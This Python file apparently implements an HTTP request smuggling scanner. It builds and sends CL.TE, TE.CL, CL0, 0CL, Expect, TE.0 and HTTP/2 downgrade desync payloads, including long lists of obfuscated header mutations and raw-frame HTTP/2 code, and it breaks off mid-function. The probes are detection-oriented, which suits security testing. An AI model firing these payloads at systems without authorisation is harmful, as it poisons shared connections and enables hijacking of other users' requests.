import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
import argparse
import socket
import h2.connection
import h2.config
import h2.events
import hpack
import hyperframe.frame
import ssl
import time
import os
import random
from tqdm import tqdm
import signal
import contextlib
import re

BLUE, RED, GREEN, RESET = '\033[94m', '\033[91m', '\033[92m', '\033[0m'
DEFAULT_METHOD = "POST"
ALL_METHODS = ["POST", "GET", "OPTIONS", "PUT", "DELETE", "PATCH"]
RECV_TIMEOUT = 1    # raw socket recv timeout (seconds)
HTTP_TIMEOUT = 5    # requests.get/health_check timeout (seconds)
DEFAULT_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3"

def make_url(host, path=""):
    """Build URL with scheme and port."""
    default_port = 443 if scheme == "https" else 80
    if target_port != default_port:
        return f"{scheme}://{host}:{target_port}{path}"
    return f"{scheme}://{host}{path}"

# --- TE mutations: default (common bypasses) ---
TE_DEFAULT = [
        "Transfer-Encoding: chunked\r\n",
        "Transfer-Encoding : chunked\r\n",                # space before colon
        "Transfer-Encoding: chunked \r\n",                # trailing space
        "Transfer-Encoding: \tchunked\r\n",               # tab before value
        " Transfer-Encoding: chunked\r\n",                # leading space
        "X: X\nTransfer-Encoding: chunked\r\n",           # header injection
        "Transfer-Encoding: \nchunked\r\n",               # newline after colon
        "Transfer-Encoding\n: chunked\r\n",               # newline before colon
        "transfer-encoding: chunked\r\n",                 # lowercase
        "TRANSFER-ENCODING: chunked\r\n",                 # uppercase
        "Transfer-Encoding: chunked\r\n"
        "Transfer-Encoding: cooked\r\n",                  # duplicate (intentional concat)
    ]

# --- TE mutations: exhaustive additions (defparam-style + exotic) ---
TE_EXTRA = [
        # case variations
        "TrAnSfEr-ENCodIng: chunked\r\n",
        "tRanSfeR-encoDinG: chunked\r\n",
        "TRANSFER-encoding: chunked\r\n",
        # invalid/confusing values
        "Transfer-Encoding: xchunked\r\n",
        "Transfer-Encoding: chunk\r\n",                   # truncated
        "Transfer-Encoding: chunked, cow\r\n",            # comma-separated
        "Transfer-Encoding: cow, chunked\r\n",            # reverse comma
        "Transfer-Encoding: cow chunked bar\r\n",         # nested values
        "Transfer-Encoding: \"chunked\"\r\n",             # quoted
        "Transfer-Encoding: 'chunked'\r\n",               # single-quoted
        # header name manipulation (defparam)
        "Transfer_Encoding: chunked\r\n",                 # underscore
        "Transfer Encoding: chunked\r\n",                 # space in name
        "Content-Encoding: chunked\r\n",                  # wrong header name
        # tab/whitespace variations
        "Transfer-Encoding\t:\tchunked\r\n",              # tabs around colon
        "Transfer-Encoding:  chunked\r\n",                # double space
        # exotic line ending / injection patterns
        "Transfer-Encoding: chunked\nX: X\r\n",
        "Transfer-Encoding: chunked\nX: X\n",
        "Transfer-Encoding: chunked\nX: X\n\n",
        # control char injections (defparam)
        "Transfer-Encoding:\x0Bchunked\r\n",              # vertical tab
        "Transfer-Encoding:\xFFchunked\r\n",              # 0xFF prefix
        "Transfer-Encoding: ch\x96nked\r\n",              # accented char in value
        "Transf\x82r-Encoding: chunked\r\n",              # accented char in name
        "Transfer-Encoding: chunked\r",                    # CR only (no LF)
        "Transfer-Encoding: chunked\t\r\n",               # tab suffix
        "Transfer\r-Encoding: chunked\r\n",               # CR in name
        # reverse dual TE
        "Transfer-Encoding: cow\r\n"
        "Transfer-Encoding: chunked\r\n",                 # reverse order duplicate
    ]

TE_HEADERS_VARIATIONS = list(TE_DEFAULT)

# --- CL mutations: default (common bypasses) ---
CL_DEFAULT = [
        "Content-Length: 30\r\n",
        "Content-Length : 30\r\n",                         # space before colon
        "Content-Length: 30\r\n"
        "Content-Length: 0\r\n",                           # duplicate CL+0 (intentional concat)
        "Content-Length: 0\r\n"
        "Content-Length: 30\r\n",                           # duplicate 0+CL (intentional concat)
        "Content-Length: \t30\r\n",                        # tab before value
        " Content-Length: 30\r\n",                         # leading space
        "X: X\nContent-Length: 30\r\n",                    # header injection
        "Content-Length\n: 30\r\n",                        # newline before colon
        "CONTENT-LENGTH: 30\r\n",                          # uppercase
    ]

# --- CL mutations: exhaustive additions ---
CL_EXTRA = [
        "Content-Length: 30\r\n"
        "Content-Length: 30\r\n",                           # duplicate same value (intentional concat)
        "Content-Length: 30\nX: X\r\n",                    # injection after CL
        "Content-Length:\n 30\r\n",                        # newline after colon
        "cOnTeNt-LeNgTh: 30\r\n",                         # mixed case
        # defparam-style additions
        "Content_Length: 30\r\n",                           # underscore
        "Content Length: 30\r\n",                           # space in name
        "Content-Length\t:\t30\r\n",                       # tabs around colon
        "Content-Length:  30\r\n",                          # double space
        "Content-Length:\x0B30\r\n",                       # vertical tab
        "Content-Length:\xFF30\r\n",                       # 0xFF prefix
        "Content-Length: 30\r",                             # CR only
        "Content-Length: 30\t\r\n",                        # tab suffix
    ]

CL_HEADERS_VARIATIONS = list(CL_DEFAULT)

EXPECT_HEADERS_VARIATIONS = [
        "Expect: 100-continue\r\n",           # vanilla (RFC 7231)
        "Expect: y 100-continue\r\n",         # obfuscated — bypassed GitLab
        "Expect: x 100-continue\r\n",         # obfuscated — PortSwigger variant
        "Expect: 100-Continue\r\n",           # case variation in value
        "EXPECT: 100-continue\r\n",           # uppercase header name
        "expect: 100-continue\r\n",           # lowercase header name
        "Expect : 100-continue\r\n",          # space before colon
        "Expect:\t100-continue\r\n",          # tab before value
        " Expect: 100-continue\r\n",          # leading space
        "Expect: 100-continue\r\n"
        "Expect: garbage\r\n",               # duplicate (intentional concatenation)
    ]

# Chunk framing variations for --chunk-ext
# Applied to terminal chunk (0\r\n) and chunk size lines
# Each entry is (terminal_chunk, description) — replaces "0\r\n\r\n" in payloads
CHUNK_EXT_TERMINAL = [
        ("0;\r\n\r\n",           "bare semicolon"),
        ("0;ext\r\n\r\n",       "extension without value"),
        ("0;foo=bar\r\n\r\n",   "extension with key=value"),
        ("0 \r\n\r\n",          "space after zero"),
        ("0\t\r\n\r\n",         "tab after zero"),
        ("00\r\n\r\n",          "double zero"),
    ]


# check if TRACE is enabled on target host (almost unrelated but very interesting if enabled)
def trace(host, user_agent):
    headers = {"User-Agent": f"{user_agent}", "X_test": "test"}
    url = make_url(host)
    r = requests.request("TRACE", url, headers=headers, verify=False)
    r2 = requests.get(url, headers=headers, verify=False)
    if r.status_code == 200 and r2.text != r.text and "X_test" in r.text:
        print_and_save_to_file(f"{RED}[!]{RESET} TRACE is enabled on the host {host}")
        print_and_save_to_file(f"{RED}[!]{RESET} TRACE response: \n"+r.text)
    else:
        print_and_save_to_file(f"{GREEN}[+]{RESET} TRACE is disabled on the host -", r.status_code)
    r3 = requests.request("FOO", url, headers=headers, verify=False)
    if r3.text == r2.text:
        print_and_save_to_file(f"{GREEN}[+]{RESET} Be careful, the host treats unknown methods as GET")

# Health check: verify host is reachable before starting any scan.
# Strict: requires 2xx/3xx to proceed. Called once at the beginning.
def health_check(host):
    try:
        r = requests.get(make_url(host), timeout=HTTP_TIMEOUT, verify=False)
        if r.status_code in range(200, 400):
            print_and_save_to_file(f"{GREEN}[+]{RESET} Health check: Host is up - {r.status_code}")
            return True
        else:
            print_and_save_to_file(f"{RED}[!]{RESET} Health check: Host returned {r.status_code} — not usable")
            return False
    except requests.exceptions.ConnectionError:
        print_and_save_to_file(f"{RED}[!]{RESET} Health check: Host is down (connection error)")
        return False
    except requests.exceptions.ReadTimeout:
        print_and_save_to_file(f"{RED}[!]{RESET} Health check: Host is not responding (timeout)")
        return False

# Sanity check: verify backend connection pool is clean between detection variations.
# Drains residual poisoning from previous smuggling attempts.
# More tolerant than health_check: retries on 404 (pool poisoning) and 5xx.
def sanity_check(host):
    drain_attempts = 5  # send up to 5 requests to purge poisoned backend connections
    for i in range(drain_attempts):
        try:
            r = requests.get(make_url(host), timeout=HTTP_TIMEOUT, verify=False)
            if r.status_code in range(200, 400):
                # Host is up, got a normal response (2xx or 3xx redirect)
                return True
            elif r.status_code == 404:
                # Likely residual poisoning from a previous smuggling attempt —
                # the frontend reused a poisoned backend connection.
                # Send more clean requests to drain the pool.
                print_and_save_to_file(f"{GREEN}[+]{RESET} Sanity check: 404 — draining poisoned connection pool ({i+1}/{drain_attempts})")
                continue
            elif r.status_code >= 500:
                # 5xx — backend might be overloaded by our requests, retry
                print_and_save_to_file(f"{GREEN}[+]{RESET} Sanity check: {r.status_code} — backend may be recovering ({i+1}/{drain_attempts})")
                continue
            else:
                # 400 etc. — host is up but behaving unexpectedly
                return True
        except requests.exceptions.ConnectionError:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Sanity check: Host is down (connection error)")
            return False
        except requests.exceptions.ReadTimeout:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Sanity check: Host is slow (timeout)")
            continue  # retry, don't give up immediately
    # All drain attempts returned 404 or timed out — pool is severely poisoned or host is broken
    print_and_save_to_file(f"{GREEN}[+]{RESET} Sanity check: could not get clean response after {drain_attempts} attempts")
    return False

# Baseline check: determine what status code the server returns for unknown paths.
# Called once before all detections. Sets globals used by all detection functions.
def baseline_check(host):
    global not_found_path, baseline_status
    suffix = "%04x" % random.randint(0, 0xFFFF)
    not_found_path = f"httpsmug_{suffix}"
    try:
        r = requests.get(make_url(host, f"/{not_found_path}"), timeout=HTTP_TIMEOUT, verify=False)
        baseline_status = r.status_code
        if baseline_status == 200:
            print_and_save_to_file(f"{RED}[!]{RESET} Baseline: server returns 200 for unknown paths — skipping HTTP/1.1 detections (would cause false positives)")
            print_and_save_to_file(f"{RED}[!]{RESET} HTTP/2 detections still available (use different detection method)")
        else:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Baseline: unknown path returns {baseline_status} (using /{not_found_path})")
    except Exception:
        baseline_status = 404
        print_and_save_to_file(f"{GREEN}[+]{RESET} Baseline: could not determine, assuming 404")

# Send the request and return True if follow-up GET returns the baseline "not found" status.
# Repeats spam_count times per call for timing-dependent desyncs.
def send_and_return_true_if_404(host, request):
    if baseline_status == 200:
        return False  # can't distinguish smuggling from normal response
    for _ in range(spam_count):
        try:
            wrapped_socket = prepare_socket(host)
            wrapped_socket.send(request.encode())
            wrapped_socket.close()
            response_2 = requests.get(make_url(host), timeout=HTTP_TIMEOUT, verify=False)
            if response_2.status_code == baseline_status:
                return True
        except (requests.exceptions.ReadTimeout, TimeoutError):
            continue
    return False

# Detect CL.TE vulnerabilities (no probs, directly 404 detection method)
def detect_clte(host, user_agent):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of CL.TE")
    found = False
    smuggled = f"GET /{not_found_path} HTTP/1.1\r\nX-Ignore: X"
    body = f"0\r\n\r\n{smuggled}"
    base_request = (
        f"{method} / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {user_agent}\r\n"
        f"{get_custom_headers()}"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        f"{body}"
    )
    for te_header in TE_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing CL.TE with header: {repr(te_header)}")
        request = base_request.replace("Transfer-Encoding: chunked\r\n", te_header)
        if send_and_return_true_if_404(host, request):
            found = True
            print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to CL.TE attack with header {repr(te_header)}:")
            print_attack_with_n_r(request)
    # Pass 2: chunk extension variations (vanilla TE header + exotic chunk framing)
    # CL must be recalculated: original terminal "0\r\n\r\n" is 5 bytes,
    # each variant has different length → CL changes accordingly
    if chunk_ext:
        smuggled_ce = f"GET /{not_found_path} HTTP/1.1\r\nX-Ignore: X"
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing CL.TE chunk extension variations")
        for terminal, desc in CHUNK_EXT_TERMINAL:
            if not sanity_check(host):
                return found
            print_and_save_to_file(f"{GREEN}[+]{RESET} Testing CL.TE chunk-ext: {desc}")
            body = terminal + smuggled_ce
            request = (
                f"{method} / HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"User-Agent: {user_agent}\r\n"
                f"{get_custom_headers()}"
                "Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: {len(body)}\r\n"
                "Transfer-Encoding: chunked\r\n"
                "\r\n"
                + body
            )
            if send_and_return_true_if_404(host, request):
                found = True
                print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to CL.TE with chunk extension ({desc}):")
                print_attack_with_n_r(request)
    return found

# Detect TE.CL vulnerabilities (no probs, directly 404 detection method)
def detect_tecl(host, user_agent):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of TE.CL")
    found = False
    # Build the smuggled request inside the chunk, compute chunk size dynamically
    smuggled_chunk_data = (
        f"{method} /{not_found_path} HTTP/1.1\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 15\r\n"
        "\r\n"
        "x=1"
    )
    chunk_hex = hex(len(smuggled_chunk_data))[2:]
    base_request = (
        f"{method} / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {user_agent}\r\n"
        f"{get_custom_headers()}"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 4\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        f"{chunk_hex}\r\n"
        f"{smuggled_chunk_data}\r\n"
        "0\r\n"
        "\r\n"
    )
    for te_header in TE_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.CL with header: {repr(te_header)}")
        request = base_request.replace("Transfer-Encoding: chunked\r\n", te_header)
        if send_and_return_true_if_404(host, request):
            found = True
            print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to TE.CL attack with header {repr(te_header)}:")
            print_attack_with_n_r(request)
    # Pass 2: chunk extension variations on terminal chunk
    if chunk_ext:
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.CL chunk extension variations")
        for terminal, desc in CHUNK_EXT_TERMINAL:
            if not sanity_check(host):
                return found
            print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.CL chunk-ext: {desc}")
            request = base_request.replace("0\r\n\r\n", terminal)
            if send_and_return_true_if_404(host, request):
                found = True
                print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to TE.CL with chunk extension ({desc}):")
                print_attack_with_n_r(request)
    return found


# Detect CL0 vulnerabilities
def detect_cl0(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of CL0")
    found = False
    smuggled = f"GET /{not_found_path} HTTP/1.1\r\nX-Ignore: X"
    base_request = (
        f"{method} /{endpoint} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {user_agent}\r\n"
        f"{get_custom_headers()}"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(smuggled)}\r\n"
        "\r\n"
        f"{smuggled}"
    )
    base_cl = f"Content-Length: {len(smuggled)}\r\n"
    for cl_header in CL_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing CL0 with header: {repr(cl_header)}")
        # Adjust CL value in variation to match smuggled length
        cl_adjusted = cl_header.replace("30", str(len(smuggled)))
        request = base_request.replace(base_cl, cl_adjusted)
        if send_and_return_true_if_404(host, request):
            found = True
            print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to CL0 attack with header {repr(cl_header)}:")
            print_attack_with_n_r(request)
    return found

# Detect 0CL vulnerabilities
def _0CL_detection(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of 0CL")
    if baseline_status == 200:
        print_and_save_to_file(f"{GREEN}[+]{RESET} Skipping — baseline is 200 (false positives)")
        return False
    second_request = (
            "GET / HTTP/1.1\r\n"
            f"X: yGET /{not_found_path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            "\r\n"
    )
    # Backend reads 20 bytes from second_request as body for first request:
    #   "GET / HTTP/1.1\r\nX: y" (20 bytes)
    # Remaining bytes form the smuggled request:
    #   "GET /{not_found_path} HTTP/1.1\r\nHost: ...\r\n\r\n"
    body_len = 20

    found = False
    for cl_header in CL_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing 0CL with header: {repr(cl_header)}")
        # Replace CL value (30) with body_len (20) in the variation string only
        cl_adjusted = cl_header.replace("30", str(body_len))
        first_request = (
            f"{method} /{endpoint} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"User-Agent: {user_agent}\r\n"
            f"{get_custom_headers()}"
            f"{cl_adjusted}"
            "\r\n"
        )
        # Both requests must be sent on the same TCP connection:
        # the backend waits for body bytes from the first request,
        # so the second request on the same connection gets consumed as body
        for _ in range(spam_count):
            wrapped_socket = prepare_socket(host)
            wrapped_socket.sendall(first_request.encode())
            first_response = b""
            timed_out = False
            while True:
                try:
                    data = wrapped_socket.recv(4096)
                    first_response += data
                    if not data or data.endswith(b"\r\n\r\n"):
                        break
                except TimeoutError:
                    timed_out = True
                    break
            # If recv timed out without any response, the frontend is processing
            # our CL header (waiting for body) — this means it's NOT a 0.CL vuln
            if timed_out and not first_response:
                print_and_save_to_file(f"{GREEN}[+]{RESET} Frontend processes this CL header (timeout, no response) — skipping")
                wrapped_socket.close()
                break
            wrapped_socket.sendall(second_request.encode())
            second_response = b""
            while True:
                try:
                    data = wrapped_socket.recv(4096)
                    second_response += data
                    if not data or data.endswith(b"\r\n\r\n"):
                        break
                except TimeoutError:
                    break
            wrapped_socket.close()
            # Analyze response: does it match the baseline "not found" status?
            second_response = extract_response(second_response)
            if str(baseline_status) in second_response[:13]:
                found = True
                print_and_save_to_file(f"{RED}[!]{RESET} {host} is vulnerable to 0CL attack with header {repr(cl_header)}:")
                print_attack_with_n_r(first_request)
                print_attack_with_n_r(second_request)
                break  # found for this variation, stop spamming
    return found


# Detect Expect-based desync (0.CL via Expect: 100-continue)
# CVE-2025-32094 (Akamai), T-Mobile $12k bounty, GitLab
# Frontend "forgets" body after non-100 response → body becomes new request
def detect_expect(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of Expect-based desync")
    if baseline_status == 200:
        print_and_save_to_file(f"{GREEN}[+]{RESET} Skipping — baseline is 200 (false positives)")
        return False
    found = False

    smuggled_body = (
        f"GET /{not_found_path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "\r\n"
    )
    body_len = len(smuggled_body)

    base_request_headers = (
        f"{method} /{endpoint} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {user_agent}\r\n"
        f"{get_custom_headers()}"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {body_len}\r\n"
        "Expect: 100-continue\r\n"
        "\r\n"
    )

    for expect_header in EXPECT_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing Expect desync with header: {repr(expect_header)}")
        request_headers = base_request_headers.replace("Expect: 100-continue\r\n", expect_header)

        for _ in range(spam_count):
            try:
                wrapped_socket = prepare_socket(host)

                # Step 1: send headers only (no body)
                wrapped_socket.sendall(request_headers.encode())

                # Step 2: read first response
                first_response = b""
                while True:
                    try:
                        data = wrapped_socket.recv(4096)
                        first_response += data
                        if not data or data.endswith(b"\r\n\r\n"):
                            break
                    except TimeoutError:
                        break

                first_status = extract_response(first_response)

                # If server sent 100 Continue, it handles Expect correctly — not vulnerable
                if "100" in first_status[:13]:
                    wrapped_socket.close()
                    break  # skip this variation entirely

                # Step 3: server responded without 100 — send body (smuggled request)
                wrapped_socket.sendall(smuggled_body.encode())

                # Step 4: read second response
                second_response = b""
                while True:
                    try:
                        data = wrapped_socket.recv(4096)
                        second_response += data
                        if not data or data.endswith(b"\r\n\r\n"):
                            break
                    except TimeoutError:
                        break

                wrapped_socket.close()
                second_status = extract_response(second_response)

                if str(baseline_status) in second_status[:13]:
                    found = True
                    print_and_save_to_file(f"{RED}[!]{RESET} {host} is vulnerable to Expect-based desync with header {repr(expect_header)}:")
                    print_attack_with_n_r(request_headers + smuggled_body)
                    break  # found for this variation, move to next
            except (ConnectionError, OSError):
                continue

    return found


# Detect TE.0 vulnerabilities
# Frontend processes TE (dechunks), backend ignores body entirely (early response)
# Dechunked body stays in backend connection buffer → smuggling
def detect_te0(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of TE.0")
    found = False
    smuggled = f"GET /{not_found_path} HTTP/1.1\r\nX-Ignore: X"
    smuggled_len = len(smuggled)
    smuggled_hex = hex(smuggled_len)[2:]
    base_request = (
        f"{method} /{endpoint} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {user_agent}\r\n"
        f"{get_custom_headers()}"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        f"{smuggled_hex}\r\n"
        f"{smuggled}\r\n"
        "0\r\n"
        "\r\n"
    )
    for te_header in TE_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.0 with header: {repr(te_header)}")
        request = base_request.replace("Transfer-Encoding: chunked\r\n", te_header)
        if send_and_return_true_if_404(host, request):
            found = True
            print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to TE.0 attack with header {repr(te_header)}:")
            print_attack_with_n_r(request)
    # Pass 2: chunk extension variations on terminal chunk
    if chunk_ext:
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.0 chunk extension variations")
        for terminal, desc in CHUNK_EXT_TERMINAL:
            if not sanity_check(host):
                return found
            print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.0 chunk-ext: {desc}")
            request = base_request.replace("0\r\n\r\n", terminal)
            if send_and_return_true_if_404(host, request):
                found = True
                print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to TE.0 with chunk extension ({desc}):")
                print_attack_with_n_r(request)
    return found


# --- HTTP/2 ---

def prepare_h2_connection(host):
    """Open a TLS socket with ALPN h2 and initialize an h2 connection."""
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_alpn_protocols(["h2"])
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s = ctx.wrap_socket(s, server_hostname=host)
    s.connect((host, target_port))
    s.settimeout(HTTP_TIMEOUT)  # H2 needs more time than raw H1 recv
    # Initialize h2 connection
    config = h2.config.H2Configuration(header_encoding="utf-8")
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    s.sendall(conn.data_to_send())
    return s, conn


def h2_send_raw(sock, stream_id, headers, body):
    """Send an HTTP/2 request using raw frames, bypassing h2 library header filtering.
    This allows forbidden headers like transfer-encoding to pass through."""
    encoder = hpack.Encoder()
    encoded_headers = encoder.encode(headers)
    hf = hyperframe.frame.HeadersFrame(stream_id=stream_id)
    hf.data = encoded_headers
    hf.flags.add("END_HEADERS")
    body_bytes = body.encode() if isinstance(body, str) else body
    if not body_bytes:
        # No body (e.g. GET) — set END_STREAM on HEADERS frame
        hf.flags.add("END_STREAM")
        sock.sendall(hf.serialize())
    else:
        sock.sendall(hf.serialize())
        df = hyperframe.frame.DataFrame(stream_id=stream_id)
        df.data = body_bytes
        df.flags.add("END_STREAM")
        sock.sendall(df.serialize())


def h2_read_responses(sock, expected=2):
    """Read HTTP/2 response frames and extract status codes per stream.
    Uses raw frame parsing (no h2 library) to avoid stream management issues."""
    statuses = {}
    decoder = hpack.Decoder()
    buf = b""
    try:
        while True:
            data = sock.recv(65535)
            if not data:
                break
            buf += data
            # Parse frames from buffer
            while len(buf) >= 9:  # minimum frame size
                length = int.from_bytes(buf[0:3], "big")
                if len(buf) < 9 + length:
                    break  # incomplete frame
                frame_type = buf[3]
                stream_id = int.from_bytes(buf[5:9], "big") & 0x7FFFFFFF
                payload = buf[9:9 + length]
                buf = buf[9 + length:]
                # HEADERS frame (type 1) — decode status
                if frame_type == 1 and stream_id > 0:
                    try:
                        headers = decoder.decode(payload)
                        for name, value in headers:
                            if name == ":status":
                                statuses[stream_id] = value
                    except Exception:
                        pass
            if len(statuses) >= expected:
                break
    except (TimeoutError, socket.timeout):
        pass
    return statuses


def h2_send_and_check_404(host, h2_headers, body):
    """Send H2 smuggling payload on stream 1, then follow-up GET on stream 3.
    Uses absorption technique: smuggled request stays 'open' in backend buffer,
    absorbs the beginning of stream 3's request → 404.
    Uses raw frames to bypass h2 library's header filtering (allows transfer-encoding).
    Repeats spam_count times for timing-dependent desyncs."""
    if baseline_status == 200:
        return False  # can't distinguish smuggling from normal response
    bs = str(baseline_status)
    follow_up_headers = [
        (":method", "GET"),
        (":path", "/"),
        (":authority", host),
        (":scheme", "https"),
    ]
    for _ in range(spam_count):
        try:
            s, conn = prepare_h2_connection(host)
            # Stream 1: smuggling payload
            h2_send_raw(s, 1, h2_headers, body)
            # Stream 3: normal GET follow-up (its bytes get absorbed by the smuggled request)
            h2_send_raw(s, 3, follow_up_headers, "")
            # Read responses
            statuses = h2_read_responses(s)
            s.close()
            r1 = statuses.get(1)
            r3 = statuses.get(3)
            # Stream 1 should succeed (200), stream 3 should get baseline status (absorbed)
            if r1 != bs and r3 == bs:
                return True
        except (ConnectionError, OSError, TimeoutError):
            continue
    return False


# Detect H2.CL — HTTP/2 request with Content-Length: 0 but body = smuggled request
# Frontend downgrades h2→h1.1, passes CL:0 but forwards DATA frame body
# Backend reads CL:0 → no body → smuggled request stays in connection → 404
def detect_h2cl(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of H2.CL")
    found = False
    # Absorption technique: no \r\n\r\n at the end — request stays "open"
    # Next request's bytes get absorbed by X-Ignore header
    smuggled = f"GET /{not_found_path} HTTP/1.1\r\nX-Ignore: X"

    if not sanity_check(host):
        return found
    print_and_save_to_file(f"{GREEN}[+]{RESET} Testing H2.CL with Content-Length: 0 (body: {len(smuggled)} bytes)")

    h2_headers = [
        (":method", method),
        (":path", f"/{endpoint}"),
        (":authority", host),
        (":scheme", "https"),
        ("content-type", "application/x-www-form-urlencoded"),
        ("user-agent", user_agent),
        ("content-length", "0"),
    ]
    # Add custom headers
    for h in custom_headers:
        name, _, value = h.partition(":")
        h2_headers.append((name.strip().lower(), value.strip()))

    if h2_send_and_check_404(host, h2_headers, smuggled):
        found = True
        print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to H2.CL smuggling:")
        burp_payload = (
            f"{method} /{endpoint} HTTP/2\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 0\r\n"
            f"\r\n"
            f"{smuggled}"
        )
        print_attack_with_n_r(burp_payload)
        print_and_save_to_file(f"{RED}[!]{RESET} Burp: set protocol to HTTP/2 in Inspector, disable 'Update Content-Length'")

    return found


# Detect H2.TE — HTTP/2 request with transfer-encoding: chunked (forbidden by spec)
# Vulnerable frontends pass TE through during h2→h1.1 downgrade
# Backend reads TE → terminal chunk 0\r\n\r\n → body done → smuggled request in buffer
def detect_h2te(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of H2.TE")
    found = False
    smuggled = f"GET /{not_found_path} HTTP/1.1\r\nX-Ignore: X"
    # Body: terminal chunk (0\r\n\r\n) + smuggled request
    # Backend reads TE: chunked → reads 0\r\n\r\n → body empty → done
    # Smuggled request stays in buffer
    body = "0\r\n\r\n" + smuggled

    if not sanity_check(host):
        return found
    print_and_save_to_file(f"{GREEN}[+]{RESET} Testing H2.TE with Transfer-Encoding: chunked")

    h2_headers = [
        (":method", method),
        (":path", f"/{endpoint}"),
        (":authority", host),
        (":scheme", "https"),
        ("content-type", "application/x-www-form-urlencoded"),
        ("user-agent", user_agent),
        ("transfer-encoding", "chunked"),
    ]
    for h in custom_headers:
        name, _, value = h.partition(":")
        h2_headers.append((name.strip().lower(), value.strip()))

    if h2_send_and_check_404(host, h2_headers, body):
        found = True
        print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to H2.TE smuggling:")
        burp_payload = (
            f"{method} /{endpoint} HTTP/2\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"{body}"
        )
        print_attack_with_n_r(burp_payload)
        print_and_save_to_file(f"{RED}[!]{RESET} Burp: set protocol to HTTP/2 in Inspector, disable 'Update Content-Length'")

    return found


# Detect H2 CRLF injection — inject Transfer-Encoding: chunked via \r\n in a header value
# Bypasses frontends that strip TE header but don't sanitize \r\n in values
# Header: "foo: bar\r\nTransfer-Encoding: chunked" → after downgrade becomes two H1 headers
def detect_h2crlf(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of H2 CRLF injection")
    found = False
    smuggled = f"GET /{not_found_path} HTTP/1.1\r\nX-Ignore: X"
    body = "0\r\n\r\n" + smuggled

    if not sanity_check(host):
        return found
    print_and_save_to_file(f"{GREEN}[+]{RESET} Testing H2 CRLF: foo: bar\\r\\nTransfer-Encoding: chunked")

    h2_headers = [
        (":method", method),
        (":path", f"/{endpoint}"),
        (":authority", host),
        (":scheme", "https"),
        ("content-type", "application/x-www-form-urlencoded"),
        ("user-agent", user_agent),
        # CRLF injection: \r\n inside header value injects TE after downgrade
        ("foo", "bar\r\nTransfer-Encoding: chunked"),
    ]
    for h in custom_headers:
        name, _, value = h.partition(":")
